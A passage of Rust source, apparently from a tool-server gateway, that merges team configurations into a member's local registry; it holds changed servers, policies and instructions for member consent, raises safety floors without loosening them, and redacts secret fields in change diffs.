            imported
        }
        // Invalid definitions remain distinct and cannot gain consent by normalization.
        _ => value.clone(),
    }
}

fn comparable_item(key: &str, value: &Value) -> Value {
    if key.starts_with("server:") {
        normalized_server(value)
    } else {
        value.clone()
    }
}

fn raw_item_hash(key: &str, value: &Value) -> String {
    crate::registry::sha256_hex(&json!(["team-member-review-v1", key, value]).to_string())
}

fn item_hash(key: &str, value: &Value) -> String {
    // Compare what is actually imported, including secret flags and launch literals.
    raw_item_hash(key, &comparable_item(key, value))
}

fn floor(policy: &Value) -> crate::registry::SafetyLevel {
    use crate::registry::SafetyLevel::{Ask, Off, Strict};
    match policy["screeningPolicy"]["minSafetyLevel"].as_str() {
        Some("strict") => Strict,
        Some("ask") => Ask,
        Some("off") => Off,
        // Invalid floors fail closed; missing floors keep legacy semantics.
        Some(_) => Strict,
        None if policy["denyDestructive"] == true => Strict,
        None if policy["screeningPolicy"]["forceHumanApproval"] == true => Ask,
        None => Off,
    }
}

fn current_policy(reg: &Registry) -> Value {
    json!({"denyDestructive": reg.team_forced_deny_destructive,
        "screeningPolicy": {
            "minSafetyLevel": reg.team_min_safety_level,
            "forceHumanApproval": reg.team_forced_human_approval,
            "forceContentDefense": reg.team_forced_content_defense,
            "forceQuarantineOnDrift": reg.team_forced_quarantine_on_drift,
            "forceBlockOnInjection": reg.team_forced_block_on_injection,
            "forcePiiRedaction": reg.team_forced_pii_redaction,
        },
        "rateLimits": reg.team.as_ref().map(|t| &t.rate_limits),
        "secretSources": reg.servers.iter().filter(|s| reg.team.as_ref().is_some_and(|t| is_team_server(s, &tag_for(&t.team_id)))).find_map(|s| s.unknown_fields.get("secretSources")).cloned().unwrap_or(Value::Null),
    })
}

fn immediate_floors(policy: &mut Value, incoming: &Value, accepted: &Value) {
    policy["screeningPolicy"]["minSafetyLevel"] = json!(floor(incoming).max(floor(accepted)));
    for key in [
        "forceHumanApproval",
        "forceContentDefense",
        "forceQuarantineOnDrift",
        "forceBlockOnInjection",
        "forcePiiRedaction",
    ] {
        policy["screeningPolicy"][key] = json!(
            incoming["screeningPolicy"][key] == true || accepted["screeningPolicy"][key] == true
        );
    }
    policy["denyDestructive"] =
        json!(incoming["denyDestructive"] == true || accepted["denyDestructive"] == true);
}

fn immediate_rate_limits(policy: &mut Value, incoming: &Value) {
    let mut caps = crate::rate_limits::parse_caps(policy);
    for cap in crate::rate_limits::parse_caps(incoming) {
        // Counters use window and tool scope, not the cap's display id. Keep both
        // scopes when one changes so tightening cannot release an accepted limit.
        if let Some(accepted) = caps
            .iter_mut()
            .find(|old| old.window == cap.window && old.tool == cap.tool)
        {
            accepted.max_calls = accepted.max_calls.min(cap.max_calls);
        } else {
            caps.push(cap);
        }
    }
    policy["rateLimits"] = json!(caps);
}

fn diff_fields(before: &Value, after: &Value, prefix: &str, fields: &mut Vec<MemberChangeField>) {
    if before == after {
        return;
    }
    if before.is_object() || after.is_object() {
        let keys: std::collections::BTreeSet<_> = before
            .as_object()
            .into_iter()
            .flat_map(|o| o.keys())
            .chain(after.as_object().into_iter().flat_map(|o| o.keys()))
            .collect();
        for key in keys {
            let path = if prefix.is_empty() {
                key.clone()
            } else {
                format!("{prefix}.{key}")
            };
            diff_fields(&before[key], &after[key], &path, fields);
        }
    } else {
        let text = |value: &Value| match value {
            Value::Null => "None".into(),
            Value::String(s) => s.clone(),
            _ => serde_json::to_string_pretty(value).unwrap_or_default(),
        };
        fields.push(MemberChangeField {
            field: if prefix.is_empty() {
                "Content".into()
            } else {
                prefix.into()
            },
            before: text(before),
            after: text(after),
        });
    }
}

fn display_server(value: &Value) -> Value {
    if value.is_null() {
        return Value::Null;
    }
    let mut display = serde_json::Map::new();
    for key in [
        "id",
        "name",
        "transport",
        "command",
        "args",
        "cwd",
        "launch",
        "url",
        "env",
        "headerKeys",
        "allowedTools",
        "disabledTools",
        "clientCredentials",
        "requestTimeoutMs",
        "initializeTimeoutMs",
    ] {
        if let Some(field) = value.get(key) {
            display.insert(key.into(), field.clone());
        }
    }
    if let Some(env) = display.get_mut("env").and_then(Value::as_array_mut) {
        for entry in env.iter_mut().filter_map(Value::as_object_mut) {
            entry.remove("value");
        }
    }
    if let Some(inputs) = display
        .get_mut("launch")
        .and_then(|launch| launch.get_mut("inputs"))
        .and_then(Value::as_array_mut)
    {
        for input in inputs.iter_mut().filter_map(Value::as_object_mut) {
            input.remove("value");
        }
    }
    if let Some(args) = value["args"].as_array() {
        let args: Vec<String> = args
            .iter()
            .filter_map(Value::as_str)
            .map(str::to_string)
            .collect();
        display.insert(
            "args".into(),
            json!(args
                .iter()
                .zip(crate::registry::secret_arg_mask(&args))
                .map(|(arg, secret)| if secret { "<redacted>" } else { arg.as_str() })
                .collect::<Vec<_>>()),
        );
    }
    if let Some(endpoint) = value["url"].as_str() {
        display.insert("url".into(), json!(preview_endpoint(endpoint)));
    }
    if let Some(credentials) = value.get("clientCredentials").filter(|v| !v.is_null()) {
        if let Ok(mut credentials) =
            serde_json::from_value::<crate::registry::ClientCredentials>(credentials.clone())
        {
            credentials.strip_secret_fields();
            display.insert("clientCredentials".into(), json!(credentials));
        } else {
            display.insert(
                "clientCredentials".into(),
                json!("Invalid authentication definition"),
            );
        }
    }
    Value::Object(display)
}

fn change_labels(key: &str, changes: &[Value]) -> Vec<Value> {
    let text = |value: &Value, fallback: &str| {
        value
            .as_str()
            .unwrap_or(fallback)
            .chars()
            .take(128)
            .collect::<String>()
    };
    changes.iter().filter(|change| {
        if let Some(id) = key.strip_prefix("server:") {
            ["serversAdded", "serversChanged", "serversRemoved"].iter().any(|field| change["summary"][field].as_array().is_some_and(|ids| ids.iter().any(|v| v == id)))
        } else { change["summary"][key] == true }
    }).map(|change| json!({
        "author": {"name": text(&change["author"]["name"], "Unknown author")},
        "at": change["at"].as_i64(),
        "via": text(&change["via"], "unknown"),
        "approvedBy": change.get("approvedBy").filter(|v| !v.is_null()).map(|value| json!({"name":text(&value["name"], "Unknown approver")})),
    })).collect()
}

/// Metadata is useful only when it covers the entire interval since member consent.
/// Missing version/baseVersion or a capped history yields an unlabelled full diff.
fn covered_changes(data: Value, since: i64, version: i64) -> Vec<Value> {
    let Some(changes) = data["changes"].as_array() else {
        return vec![];
    };
    let mut expected = version;
    for change in changes {
        if change["version"].as_i64() != Some(expected) {
            return vec![];
        }
        let Some(base) = change["baseVersion"].as_i64() else {
            return vec![];
        };
        if base >= expected {
            return vec![];
        }
        expected = base;
        if expected <= since {
            return changes
                .iter()
                .take_while(|c| c["version"].as_i64().unwrap_or(0) > since)
                .cloned()
                .collect();
        }
    }
    vec![]
}

fn fetch_change_labels(
    conn: &TeamConnection,
    token: &str,
    since: i64,
    version: i64,
) -> Result<Vec<Value>, String> {
    let response = match agent(&conn.server_url)
        .get(&format!(
            "{}/teams/{}/config/changes?since={since}",
            base(&conn.server_url),
            conn.team_id
        ))
        .set_header("authorization", &format!("Bearer {token}"))
        .call()
        .retain_status_body()
    {
        Ok(response) => require_no_redirect(response)?,
        Err(crate::http_client::Error::Status(404, _)) => return Ok(vec![]),
        Err(error) => return Err(stringify(error)),
    };
    let data = response
        .into_body()
        .with_config()
        .limit(u64::MAX)
        .read_json()
        .map_err(|e| e.to_string())?;
    Ok(covered_changes(data, since, version))
}

fn seed_member_review(reg: &Registry, team_id: &str, config: &Value, review: &mut MemberReview) {
    review.accepted = review_items(&json!({"servers":[]}));
    review.accepted.insert("policy".into(), current_policy(reg));
    if let Some(team) = &reg.team {
        review.accepted_version = team.last_version;
        review.accepted_instructions_version = team.team_instructions_version;
        if let Some(content) = &team.team_instructions_content {
            review
                .accepted
                .insert("instructions".into(), json!(content));
        }
        review
            .accepted
            .insert("callAuditExport".into(), json!(team.call_audit_export));
    }
    for server in reg
        .servers
        .iter()
        .filter(|s| s.source.as_deref() == Some(&tag_for(team_id)))
    {
        let original = saved_team_original_id(server).or_else(|| {
            reg.team
                .as_ref()?
                .managed_server_ids
                .get(&server.id)
                .map(String::as_str)
        });
        let incoming = config["servers"]
            .as_array()
            .into_iter()
            .flatten()
            .find(|item| {
                team_entry_original_id(item) == original
                    || original.is_none()
                        && format!(
                            "team_{}",
                            slugify_id(team_entry_original_id(item).unwrap_or(""))
                        ) == server.id
            });
        let Some(original) = original.or_else(|| incoming.and_then(team_entry_original_id)) else {
            continue;
        };
        let mut saved = json!(server);
        // Compare the imported definition, excluding member-local setup and switches.
        saved["id"] = json!(format!("team_{}", slugify_id(original)));
        saved["enabled"] = json!(false);
        saved.as_object_mut().unwrap().remove("inheritEnv");
        saved.as_object_mut().unwrap().remove("hidePrompts");
        saved.as_object_mut().unwrap().remove("preferModern");
        if let Some(launch) = &server.launch {
            saved["launch"] = json!(launch.without_values());
        }
        for env in saved["env"].as_array_mut().into_iter().flatten() {
            if let Some(object) = env.as_object_mut() {
                object.remove("value");
            }
        }
        if let Some(object) = saved.as_object_mut() {
            object.remove(HELD_CHANGE_FIELD);
            object.remove("teamEnableReview");
        }
        let matches = incoming.is_some_and(|item| {
            let entry = match classify_team_server(item, &tag_for(team_id)) {
                TeamClass::Ready(entry) | TeamClass::Review(entry) => entry,
                _ => return false,
            };
            let mut imported = json!(entry);
            // Old rows may have no original-id marker.
            imported
                .as_object_mut()
                .unwrap()
                .remove(TEAM_ORIGINAL_ID_FIELD);
            let mut saved = saved.clone();
            saved
                .as_object_mut()
                .unwrap()
                .remove(TEAM_ORIGINAL_ID_FIELD);
            imported == saved
        });
        let mut definition = incoming.filter(|_| matches).cloned().unwrap_or_else(|| {
            let mut definition = saved.clone();
            definition["id"] = json!(original);
            definition
        });
        // The profile overlays own the already-applied team allow-list.
        if let Some(scope) = reg
            .profiles
            .iter()
            .find_map(|profile| profile.tool_scope.get(&server.id))
        {
            definition["allowedTools"] = json!(scope);
        }
        review
            .accepted
            .insert(format!("server:{original}"), definition);
    }
    // Equivalent policy representations should not invent a migration review.
    let incoming = review_items(config)["policy"].clone();
    let mut comparable = incoming.clone();
    immediate_floors(&mut comparable, &incoming, &json!({}));
    let mut current = current_policy(reg);
    immediate_floors(&mut current, &current_policy(reg), &json!({}));
    if comparable == current {
        review.accepted.insert("policy".into(), incoming);
    }
}

/// Stage every changed control-plane item. Definitions use the existing review gate;
/// instructions, policy and export use the same queue and member decision.
pub fn stage_team_config(
    reg: &mut Registry,
    team_id: &str,
    config: &Value,
    version: i64,
    labels: &[Value],
) -> Result<MergeOutcome, String> {
    let mut review = member_review(reg)?;
    if review.accepted.is_empty() {
        seed_member_review(reg, team_id, config, &mut review);
    }
    let mut latest = review_items(config);
    // The merge drops unusable, blocked and duplicate definitions. They revoke
    // prior consent just like removal, rather than offering to keep an old copy.
    latest.retain(|key, value| {
        !key.starts_with("server:")
            || matches!(
                classify_team_server(value, &tag_for(team_id)),
                TeamClass::Ready(_) | TeamClass::Review(_)
            )
    });
    if latest.get("instructions") != review.latest.get("instructions") {
        review.instructions_version = version;
    }
    let previous_keys: Vec<_> = review.latest.keys().cloned().collect();
    review.latest = latest;
    // Stopping export revokes prior acceptance. Rejected enablement hashes stay rejected.
    if review.latest.get("callAuditExport") == Some(&json!(false)) {
        review
            .accepted
            .insert("callAuditExport".into(), json!(false));
    }
    review.version = version;
    review.pending.clear();
    let keys: std::collections::BTreeSet<String> = review
        .latest
        .keys()
        .chain(review.accepted.keys())
        .chain(review.rejected.keys())
        .chain(previous_keys.iter())
        .cloned()
        .collect();
    for key in keys {
        let before = review.accepted.get(&key).cloned().unwrap_or(Value::Null);
        let after = review.latest.get(&key).cloned().unwrap_or(Value::Null);
        // Removal is a tightening. Forget consent and rejection history so the
        // same identity returning later always starts a fresh new-server review.
        if key.starts_with("server:") && !review.latest.contains_key(&key) {
            if let Some(managed) = reg
                .servers
                .iter()
                .find(|server| {
                    server.source.as_deref() == Some(&tag_for(team_id))
                        && saved_team_original_id(server) == Some(&key[7..])
                })
                .map(|server| server.id.clone())
            {
                crate::local_auth::revoke_personal_route(reg, team_id, &managed);
            }
            review.accepted.remove(&key);
            review.rejected.remove(&key);
            review.held_access.remove(&key[7..]);
            continue;
        }
        if comparable_item(&key, &before) == comparable_item(&key, &after)
            || (before.is_null()
                && (after == false
                    || (key == "policy"
                        && after
                            == json!({"denyDestructive":false,"screeningPolicy":{},"rateLimits":[]}))))
        {
            continue;
        }
        let hash = item_hash(&key, &after);
        if review.rejected.get(&key).is_some_and(|hashes| {
            hashes.contains(&hash) || hashes.contains(&raw_item_hash(&key, &after))
        }) {
            continue;
        }
        let title = if let Some(server_id) = key.strip_prefix("server:") {
            format!(
                "Server: {}",
                after["name"]
                    .as_str()
                    .or(before["name"].as_str())
                    .unwrap_or(server_id)
            )
        } else {
            match key.as_str() {
                "instructions" => "Team instructions",
                "policy" => "Team policy",
                _ => "Call-log export",
            }
            .into()
        };
        let (a, b) = if key.starts_with("server:") {
            (display_server(&before), display_server(&after))
        } else {
            (before.clone(), after.clone())
        };
        let mut fields = Vec::new();
        diff_fields(&a, &b, "", &mut fields);
        if fields.is_empty() {
            fields.push(MemberChangeField {
                field: "Hidden or secret fields changed".into(),
                before: "Previously accepted hidden fields".into(),
                after: "Changed hidden fields (values redacted)".into(),
            });
        }
        review.pending.insert(
            key.clone(),
            MemberChange {
                key: key.clone(),
                title,
                hash,
                fields,
                labels: change_labels(&key, labels),
                before,
                after,
            },
        );
    }
    for key in review
        .pending
        .keys()
        .filter(|key| key.starts_with("server:"))
    {
        let original = &key[7..];
        review
            .held_access
            .entry(original.into())
            .or_insert_with(|| {
                let server = reg.servers.iter().find(|s| {
                    s.source.as_deref() == Some(&tag_for(team_id))
                        && saved_team_original_id(s) == Some(original)
                });
                HeldAccess {
                    existed: server.is_some(),
                    enabled: server.is_some_and(|s| reg.server_enabled(&s.id)),
                    profiles: server
                        .map(|s| {
                            reg.profiles
                                .iter()
                                .filter(|p| p.enabled_server_ids.contains(&s.id))
                                .map(|p| p.id.clone())
                                .collect()
                        })
                        .unwrap_or_default(),
                }
            });
    }
    let outcome = apply_review_state(reg, team_id, &review, true)?;
    if review.latest.len() == review.accepted.len()
        && review.latest.iter().all(|(key, value)| {
            comparable_item(key, value)
                == comparable_item(key, review.accepted.get(key).unwrap_or(&Value::Null))
        })
    {
        review.accepted_version = version;
    }
    review.held_access.retain(|id, _| {
        review.pending.contains_key(&format!("server:{id}"))
            || !review.accepted.contains_key(&format!("server:{id}"))
    });
    save_member_review(reg, &review);
    Ok(outcome)
}

fn apply_review_state(
    reg: &mut Registry,
    team_id: &str,
    review: &MemberReview,
    tighten: bool,
) -> Result<MergeOutcome, String> {
    let mut policy = review
        .accepted
        .get("policy")
        .cloned()
        .unwrap_or(json!({"denyDestructive":false,"screeningPolicy":{},"rateLimits":[]}));
    if tighten {
        let accepted = policy.clone();
        let latest = review.latest.get("policy").unwrap_or(&Value::Null);
        immediate_floors(&mut policy, latest, &accepted);
        immediate_rate_limits(&mut policy, latest);
    }
    policy["screeningPolicy"]["minSafetyLevel"] = json!(floor(&policy));
    // Secret-source restrictions apply immediately, including while policy review is pending.
    policy["secretSources"] = review
        .latest
        .get("policy")
        .and_then(|v| v.get("secretSources"))
        .cloned()
        .unwrap_or(Value::Null);
    let mut effective = policy;
    effective["callAuditExport"] = review
        .accepted
        .get("callAuditExport")
        .cloned()
        .unwrap_or(json!(false));
    // Export can stop immediately; re-enabling always requires a new decision.
    if review.latest.get("callAuditExport") == Some(&json!(false)) {
        effective["callAuditExport"] = json!(false);
    }
    let keys: std::collections::BTreeSet<_> = review
        .latest
        .keys()
        .chain(review.accepted.keys())
        .filter(|k| k.starts_with("server:"))
        .collect();
    let mut held = HashSet::new();
    let servers: Vec<Value> = keys
        .into_iter()
        .filter_map(|key| {
            let accepted = review.accepted.get(key).cloned().unwrap_or(Value::Null);
            let latest = review.latest.get(key).cloned().unwrap_or(Value::Null);
            if review.pending.contains_key(key) || accepted.is_null() && !latest.is_null() {
                held.insert(key[7..].to_string());
            }
            // Keep the accepted definition and local authentication until consent.
            // New, rejected definitions stay visible but cannot run.
            let definition = if accepted.is_null() { latest } else { accepted };
            (!definition.is_null()).then_some(definition)
        })
        .collect();
    effective["servers"] = json!(servers);
    let mut outcome = apply_team_config(reg, team_id, &effective);
    for server in reg
        .servers
        .iter_mut()
        .filter(|s| s.source.as_deref() == Some(&tag_for(team_id)))
    {
        if saved_team_original_id(server).is_some_and(|id| held.contains(id)) {
            server.require_team_enable_review();
            server
                .unknown_fields
                .insert(HELD_CHANGE_FIELD.into(), json!(true));
            server.enabled = false;
            for profile in &mut reg.profiles {
                profile.enabled_server_ids.retain(|id| id != &server.id);
            }
        } else {
            server.unknown_fields.remove(HELD_CHANGE_FIELD);
            if let Some(access) =
                saved_team_original_id(server).and_then(|id| review.held_access.get(id))
            {
                if access.existed {
                    server.enabled = access.enabled;
                    // Content review is complete even when the member's switch stays off.
                    server.unknown_fields.remove("teamEnableReview");
                    for profile in &mut reg.profiles {
                        profile.enabled_server_ids.retain(|id| id != &server.id);
                        if access.profiles.contains(&profile.id) {
                            profile.enabled_server_ids.push(server.id.clone());
                        }
                    }
                }
            }
        }
    }
    outcome.review = review.pending.len();
    Ok(outcome)
}

pub fn server_change_held(reg: &Registry, server_id: &str) -> bool {
    reg.servers
        .iter()
        .any(|s| s.id == server_id && s.unknown_fields.get(HELD_CHANGE_FIELD) == Some(&json!(true)))
}

fn decide_member_change(
    reg: &mut Registry,
    key: &str,
    hash: &str,
    accept: bool,
) -> Result<(), String> {
    let team_id = reg
        .team
        .as_ref()
        .ok_or("not connected to a team")?
        .team_id
        .clone();
    let mut review = member_review(reg)?;
    let change = review
        .pending
        .get(key)
        .ok_or("This change is no longer pending. Review the current queue.")?
        .clone();
    if change.hash != hash || item_hash(key, review.latest.get(key).unwrap_or(&Value::Null)) != hash
    {
        return Err("The team change was updated. Review its new content before accepting.".into());
    }
    if accept {
        if change.after.is_null() && key.starts_with("server:") {
            review.accepted.remove(key);
        } else {
            review.accepted.insert(key.into(), change.after);
            if key == "instructions" {
                review.accepted_instructions_version = review.instructions_version;
            }
        }
    } else {
        review
            .rejected
            .entry(key.into())
            .or_default()
            .push(hash.into());
    }
    review.pending.remove(key);
    // Accepting another item must never release a safety floor still awaiting review.
    apply_review_state(reg, &team_id, &review, !(accept && key == "policy"))?;
    let mut references_reviewed = true;
    if accept {
        if let Some(original) = key.strip_prefix("server:") {
            if let Some(server) = reg.servers.iter_mut().find(|s| {
                saved_team_original_id(s) == Some(original)
                    && s.source.as_deref() == Some(&tag_for(&team_id))
            }) {
                let reviewed = match classify_team_server(&review.latest[key], &tag_for(&team_id)) {
                    TeamClass::Review(mut entry) | TeamClass::Ready(mut entry) => {
                        entry.id = server.id.clone();
                        Some(entry)
                    }
                    _ => None,
                };
                references_reviewed =
                    crate::secret_refs::check_reviewed_definition(server, reviewed.as_ref())
                        .is_ok();
                if !references_reviewed {
                    server.require_team_enable_review();
                    server.enabled = false;
                    for profile in &mut reg.profiles {
                        profile.enabled_server_ids.retain(|id| id != &server.id);
                    }
                }
            }
        }
    }
    if accept && references_reviewed {
        if let Some(original) = key.strip_prefix("server:").filter(|id| {
            review
                .held_access
                .get(*id)
                .is_none_or(|access| !access.existed)
        }) {
            if let Some(id) = reg
                .servers
                .iter()
                .find(|s| {
                    saved_team_original_id(s) == Some(original)
                        && s.source.as_deref() == Some(&tag_for(&team_id))
                })
                .map(|s| s.id.clone())
            {
                let profile = reg.active_profile_id();
                crate::registry_controller::apply_server_enabled(reg, &profile, &id, true, true)?;
            }
        }
    }
    if let Some(original) = key.strip_prefix("server:") {
        review.held_access.remove(original);
    }
    if review.latest.len() == review.accepted.len()
        && review.latest.iter().all(|(key, value)| {
            comparable_item(key, value)
                == comparable_item(key, review.accepted.get(key).unwrap_or(&Value::Null))
        })
    {
        review.accepted_version = review.version;
    }
    save_member_review(reg, &review);
    Ok(())
}

fn apply_accepted_instructions(team_id: &str) -> Result<(), String> {
    let path = crate::registry::resolved_path().ok_or("Could not resolve registry path")?;
    // Serialize desktop and daemon writers before reading the accepted content.
    let _instructions = crate::registry::lock_at(&path.with_file_name("team-instructions"))
        .map_err(|e| e.replace("registry", "team instructions file"))?;
    let reg = crate::registry::load()?;
    let Some(team) = reg.team.as_ref().filter(|team| team.team_id == team_id) else {
        return Ok(());
    };
    let review = member_review(&reg)?;
    if let Some(content) = review.accepted.get("instructions") {
        apply_instructions(
            team_id,
            review.accepted_instructions_version,
            content.as_str(),
        )
    } else {
        relocate_stored_instructions(&team.team_id)
    }
}

pub fn review_team_change(key: &str, hash: &str, accept: bool) -> Result<Registry, String> {
    let (reg, ()) = crate::registry::update(|reg| decide_member_change(reg, key, hash, accept))?;
    if accept && key == "instructions" {
        let team = reg.team.as_ref().ok_or("not connected to a team")?;
        apply_accepted_instructions(&team.team_id)
            .map_err(|e| format!("Instructions accepted, but local setup needs attention: {e}"))?;
    }
    crate::registry::load()
}

/// Keep a member's explicit off decision while a replacement is awaiting review.
pub(crate) fn remember_held_disable(
    reg: &mut Registry,
    profile_id: &str,
    server_id: &str,
) -> Result<(), String> {
    if !server_change_held(reg, server_id) {
        return Ok(());
    }
    let original = reg
        .servers
        .iter()
        .find(|s| s.id == server_id)
        .and_then(saved_team_original_id)
        .map(str::to_string);
    let mut review = member_review(reg)?;
    if let Some(access) = original.and_then(|id| review.held_access.get_mut(&id)) {
        if reg.version >= 3 {
            access.enabled = false;
        } else {
            access.profiles.retain(|id| id != profile_id);
            access.enabled = !access.profiles.is_empty();
        }
    }
    save_member_review(reg, &review);
    Ok(())
}

/// Member access before a held change, used to restore a personal route on leave.
pub(crate) fn held_server_access(reg: &Registry, server_id: &str) -> Option<(bool, Vec<String>)> {
    let original = saved_team_original_id(reg.servers.iter().find(|s| s.id == server_id)?)?;
    let review = member_review(reg).ok()?;
    let access = review.held_access.get(original)?;
    Some((access.enabled, access.profiles.clone()))
}

// --- merge (pure, testable) ---

fn tag_for(team_id: &str) -> String {
    format!("team:{team_id}")
}

fn is_team_server(s: &ServerEntry, tag: &str) -> bool {
    s.source.as_deref() == Some(tag)
}

/// Merge a team config (registry-format JSON `{ servers, denyDestructive?, screeningPolicy? }`)
/// into the local registry. Team servers are tagged `source = "team:<id>"`, their ids prefixed
/// `team_`, with local consent and global enablement preserved. Re-running
/// REPLACES this team's servers (a removed team server disappears) while leaving the
/// member's own servers and profiles untouched. A team `denyDestructive: true` and any
/// `screeningPolicy` force-flags are adopted tighten-only: policy can only raise safety,
/// never loosen it. Returns how many servers were merged and how many were skipped for
/// safety (local/stdio or private-URL entries).
/// Outcome of merging a team config: `applied` = public remote servers merged,
/// `review` = servers left OFF awaiting consent, including changed public remotes,
/// `blocked` = link-local / cloud-metadata URLs refused outright.
#[derive(Debug, Default, Clone, Copy)]
pub struct MergeOutcome {
    pub applied: usize,
    pub review: usize,
    pub blocked: usize,
}

/// How one team-config server is treated on the member's machine.
pub(crate) enum TeamClass {
    /// No name/id, or an unusable shape — ignored silently.
    Skip,
    /// Link-local / cloud-metadata URL: SSRF-to-credentials, never synced.
    Blocked,
    /// Public remote server: safe to auto-enable only for a new local identity.
    Ready(ServerEntry),
    /// Runs a local command, or points at a loopback/LAN address: synced but never
    /// auto-run. The member must enable it after seeing the command (informed consent).
    Review(ServerEntry),
}

const TEAM_ORIGINAL_ID_FIELD: &str = "teamOriginalId";

fn team_entry_original_id(value: &Value) -> Option<&str> {
    value
        .get("id")
        .and_then(Value::as_str)
        .filter(|id| !id.is_empty())
        .or_else(|| {
            value
                .get("name")
                .and_then(Value::as_str)
                .filter(|name| !name.is_empty())
        })
}

fn saved_team_original_id(server: &ServerEntry) -> Option<&str> {
    server
        .unknown_fields
        .get(TEAM_ORIGINAL_ID_FIELD)
        .and_then(Value::as_str)
}

fn team_id_conflicts(id: &str, used: &[String]) -> bool {
    used.iter()
        .any(|existing| crate::registry::ids_collide(id, existing))
}

/// A local id owns a member's vaulted credentials and profile consent. Reuse it
/// only for the same original team entry. Old rows lack that identity, so an
/// ambiguous slug collision gets a fresh deterministic id instead of another
/// server's credentials.
fn local_team_server_id(
    entry: &ServerEntry,
    tag: &str,
    previous: &[ServerEntry],
    used: &[String],
    slug_collides: bool,
) -> String {
    use sha2::{Digest, Sha256};

    let base = &entry.id;
    let original = saved_team_original_id(entry).expect("classified team entry has identity");
    let identified: Vec<_> = previous
        .iter()
        .filter(|old| saved_team_original_id(old) == Some(original))
        .collect();
    if identified.len() == 1 && !team_id_conflicts(&identified[0].id, used) {
        return identified[0].id.clone();
    }

    // One upgrade-time match can preserve an older server's vault keys. Never
    // guess between legacy rows whose distinct original ids share a slug.
    if identified.is_empty() && !slug_collides {
        let fingerprint = consent_fingerprint(entry);
        let legacy: Vec<_> = previous
            .iter()
            .filter(|old| saved_team_original_id(old).is_none())
            // A suffix can be another original id (including numeric ids like
            // db-2), not merely unique_id's collision counter. Without the
            // original identity it cannot establish ownership of vault keys
            // or standing consent. Only the exact legacy base is reusable.
            .filter(|old| old.id == *base)
            .filter(|old| old.name == entry.name && consent_fingerprint(old) == fingerprint)
            .collect();
        if legacy.len() == 1 && !team_id_conflicts(&legacy[0].id, used) {
            return legacy[0].id.clone();
        }
    }

    // New entries always include the team identity, even without a current
    // collision. Leaving a team removes its rows but retains its vault keys;
    // another team's same-named entry must not inherit those credentials. Include
    // the initial definition too: removing and re-adding the same original id
    // with a different destination must not bypass the consent checks on updates.
    let digest =
        Sha256::digest(format!("{tag}\0{original}\0{}", consent_fingerprint(entry)).as_bytes());
    let suffix = digest[..8]
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect::<String>();
    let stem = format!("{base}-{suffix}");
    let mut candidate = stem.clone();
    let mut attempt = 2;
    while team_id_conflicts(&candidate, used)
        || previous
            .iter()
            .any(|old| crate::registry::ids_collide(&candidate, &old.id))
    {
        candidate = format!("{stem}-{attempt}");
        attempt += 1;
    }
    candidate
}

fn restore_personal_definition(entry: &mut ServerEntry, old: &ServerEntry) {
    // `hidePrompts` is this member's local choice and is never part of the shared
    // definition, so a re-sync must not turn it back off.
    entry.hide_prompts = old.hide_prompts;
    // So is `preferModern` (#1438): which handshake this member's Toolport tries
    // first is local, and a re-sync must not switch it back to legacy-first.
    entry.prefer_modern = old.prefer_modern;
    if old.unknown_fields.get("personalSyncEntry") != Some(&json!(true)) {
        restore_local_references(entry, old);
        return;
    }
    // Capture the cloud reference before applying the member-local override.
    crate::personal_sync::restore_local(entry, old);
    // Keep destination namespaces and the local review snapshot across governance.
    for key in [
        "personalSyncEntry",
        "personalSyncCredentialDestination",
        "syncExecutionReview",
    ] {
        if let Some(value) = old.unknown_fields.get(key) {
            entry.unknown_fields.insert(key.into(), value.clone());
        }
    }
}

pub fn apply_team_config(reg: &mut Registry, team_id: &str, team_cfg: &Value) -> MergeOutcome {
    let tag = tag_for(team_id);
    let previous: Vec<ServerEntry> = reg
        .servers
        .iter()
        .filter(|server| is_team_server(server, &tag))
        .cloned()
        .collect();

    // Activation pilot builds persisted the raw binding on the connection before
    // main introduced per-entry original IDs. Carry only unique explicit bindings
    // into main's identity allocator; never infer them from normalized prefixes.
    let mut previous = previous;
    if let Some(conn) = reg.team.as_ref().filter(|conn| conn.team_id == team_id) {
        for server in &mut previous {
            if saved_team_original_id(server).is_none() {
                if let Some(raw) = conn.managed_server_ids.get(&server.id) {
                    if conn
                        .managed_server_ids
                        .values()
                        .filter(|value| *value == raw)
                        .count()
                        == 1
                    {
                        server
                            .unknown_fields
                            .insert(TEAM_ORIGINAL_ID_FIELD.into(), json!(raw));
                    }
                }
            }
        }
    }

    // 1. Capture the prior generation of this team's servers, and which of them the
    //    member had INCLUDED IN EACH ACCESS SET. That enablement is their standing consent for
    //    the review-required ones, so we re-apply it per profile after the replace instead
    //    of forcing a re-approval on every sync. Capturing each set keeps an explicitly
    //    scoped client's membership from being stripped on every sync.
    let old_ids: Vec<String> = previous.iter().map(|server| server.id.clone()).collect();
    // What the member actually consented to, per id: the execution-relevant fields of the
    // entry as it stood when they enabled it. Standing consent is restored below only for a
    // review server whose new entry has the SAME fingerprint. An org config that keeps an
    // id but changes the command (or turns a public URL into a local command) therefore
    // arrives OFF again and is counted for review, instead of running at the next gateway
    // start on a consent the member gave to something else (SBS-1017).
    let prev_consent: HashMap<String, String> = previous
        .iter()
        .map(|s| (s.id.clone(), consent_fingerprint(s)))
        .collect();
    // Team definitions deliberately omit setup values. Match saved member
    // values by the original team id, which survives a local slug collision or
    // a reorder. For pre-upgrade rows without that id, the local-id fallback is
    // used only if local_team_server_id can make an unambiguous legacy match.
    let mut previous_original_counts: HashMap<&str, usize> = HashMap::new();
    for server in &previous {
        if let Some(original) = saved_team_original_id(server) {
            *previous_original_counts.entry(original).or_default() += 1;
        }
    }
    let local_launch_values_by_original: HashMap<String, HashMap<String, String>> = previous
        .iter()
        .filter_map(|server| {
            let original = saved_team_original_id(server)?;
            (previous_original_counts.get(original) == Some(&1))
                .then(|| (original.to_string(), plain_launch_values(server)))
        })
        .collect();
    let legacy_launch_values_by_id: HashMap<String, HashMap<String, String>> = previous
        .iter()
        .filter(|server| saved_team_original_id(server).is_none())
        .map(|server| (server.id.clone(), plain_launch_values(server)))
        .collect();
    let previous_global: HashMap<String, bool> = reg
        .servers
        .iter()
        .map(|s| (s.id.clone(), s.enabled))
        .collect();
    let prev_enabled_by_profile: std::collections::HashMap<
        String,
        std::collections::HashSet<String>,
    > = reg
        .profiles
        .iter()
        .map(|p| {
            let enabled: std::collections::HashSet<String> = p
                .enabled_server_ids
                .iter()
                .filter(|id| old_ids.contains(id))
                .cloned()
                .collect();
            (p.id.clone(), enabled)
        })
        .collect();
    reg.servers.retain(|s| !is_team_server(s, &tag));
    for p in &mut reg.profiles {
